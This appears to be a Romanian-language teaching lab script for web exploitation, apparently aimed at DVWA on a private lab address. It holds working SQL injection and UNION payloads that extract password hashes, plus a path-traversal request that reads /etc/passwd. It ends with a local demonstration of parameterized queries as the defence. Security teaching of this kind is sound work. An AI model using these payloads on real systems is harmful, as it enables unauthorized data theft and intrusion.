"""
sqli.py - exploatare web (Lucrarea B).
B1 reper (cerere legitima)        B2/B3 confirmare SQLi prin lungime
B4 Local File Inclusion (LFI)     B5 extragere hash-uri cu UNION
B6 apararea: interogari parametrizate

Rulare din Laborator_5:
    python sqli.py http://192.168.56.101/
"""
import argparse
import os
import re
import sqlite3
import sys
from urllib.parse import urljoin

# ca `python sqli.py` sa gaseasca pachetul arsenal (radacina = dosarul curent)
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

from arsenal.web.client import ia


# payload-urile le tin intr-un singur loc, usor de extins
PAYLOADS_SQLI = [
    "1' OR '1'='1",
    "1' OR 1=1-- -",
    "1' AND '1'='2",       # conditie falsa: raspuns gol -> reper de contrast
]
PAYLOAD_UNION = "1' UNION SELECT user, password FROM users-- -"
PAYLOAD_LFI = "../../../../etc/passwd"


def _lungime(tinta, params):
    """Lungimea corpului raspunsului pentru niste parametri; -1 la eroare."""
    try:
        return len(ia(tinta, params=params).text)
    except Exception as e:
        print(f"     [eroare conexiune] {e}")
        return -1


def sqli(baza):
    url = urljoin(baza, "vulnerabilities/sqli/")
    print("== B1-B3. SQL Injection (diferenta de lungime) ==")

    # B1. reper: cererea legitima id=1
    reper = _lungime(url, {"id": "1", "Submit": "Submit"})
    print(f"[B1] raspuns legitim (id=1): {reper} octeti")
    if reper < 0:
        print("     tinta inaccesibila, sar peste restul SQLi")
        return

    # B2/B3. trec prin lista de payload-uri si compar cu reperul
    print("[B2/B3] testez payload-urile:")
    for pl in PAYLOADS_SQLI:
        lung = _lungime(url, {"id": pl, "Submit": "Submit"})
        if lung < 0:
            continue
        if lung > reper:
            verdict = "VULNERABIL (mai lung -> a intors date in plus)"
        elif lung < reper:
            verdict = "raspuns gol (conditie falsa)"
        else:
            verdict = "neschimbat"
        print(f"     {pl:<18} -> {lung:>5} octeti  [{verdict}]")


def lfi(baza):
    url = urljoin(baza, "vulnerabilities/fi/")
    print("\n== B4. Local File Inclusion / Path Traversal ==")
    print(f"[B4] cer page={PAYLOAD_LFI}")
    try:
        r = ia(url, params={"page": PAYLOAD_LFI})
    except Exception as e:
        print(f"     [eroare] {e}")
        return
    if "root:" in r.text:
        print("     LFI CONFIRMAT (am citit /etc/passwd):")
        # curat eventualele tag-uri HTML din jur (ex. <pre>) inainte sa caut liniile
        text = re.sub(r"<[^>]+>", "", r.text)
        linii = [l for l in text.splitlines()
                 if re.match(r"^[a-z_][a-z0-9_-]*:.*:/", l)]
        for l in linii[:3]:
            print("       " + l)
    else:
        print("     semnatura 'root:' nu apare -> probabil nu e vulnerabil")


def union(baza):
    url = urljoin(baza, "vulnerabilities/sqli/")
    print("\n== B5. Extragere hash-uri cu UNION SELECT ==")
    print(f"[B5] payload: {PAYLOAD_UNION}")
    try:
        r = ia(url, params={"id": PAYLOAD_UNION, "Submit": "Submit"})
    except Exception as e:
        print(f"     [eroare] {e}")
        return
    hashuri = sorted(set(re.findall(r"\b[a-f0-9]{32}\b", r.text)))
    if hashuri:
        print(f"     {len(hashuri)} hash-uri MD5 extrase din tabela users:")
        for h in hashuri:
            print(f"       {h}")
    else:
        print("     niciun hash gasit (verifica sesiunea / nivelul de securitate)")


def aparare():
    """B6. Aceeasi injectie, pe un sqlite local, cu si fara parametrizare.
    Ruleaza complet local - nu atinge nicio tinta."""
    print("\n== B6. Apararea: interogari parametrizate ==")
    db = sqlite3.connect(":memory:")
    db.execute("CREATE TABLE cont(nume TEXT, parola TEXT)")
    db.executemany("INSERT INTO cont VALUES (?,?)",
                   [("ana", "s3cret"), ("admin", "r00t"), ("ion", "qwerty")])

    rau = "' OR '1'='1"
    print(f"[B6] intrare atacator: {rau}")

    # varianta GRESITA: datele intra in comanda prin concatenare
    q_rau = "SELECT * FROM cont WHERE nume='" + rau + "'"
    expuse = db.execute(q_rau).fetchall()
    print(f"     concatenat  -> {q_rau}")
    print(f"                   rezultat: {expuse}  <- TOATE conturile expuse")

    # varianta CORECTA: motorul separa codul de date
    q_ok = "SELECT * FROM cont WHERE nume = ?"
    sigur = db.execute(q_ok, (rau,)).fetchall()
    print(f"     parametrizat-> {q_ok}  cu valoarea {rau!r}")
    print(f"                   rezultat: {sigur}  <- niciun cont expus")


def main():
    p = argparse.ArgumentParser(description="Exploatare web pentru laborator")
    p.add_argument("tinta", nargs="?", default="http://192.168.56.101/")
    a = p.parse_args()
    baza = a.tinta if a.tinta.endswith("/") else a.tinta + "/"

    sqli(baza)
    lfi(baza)
    union(baza)
    aparare()


if __name__ == "__main__":
    main()
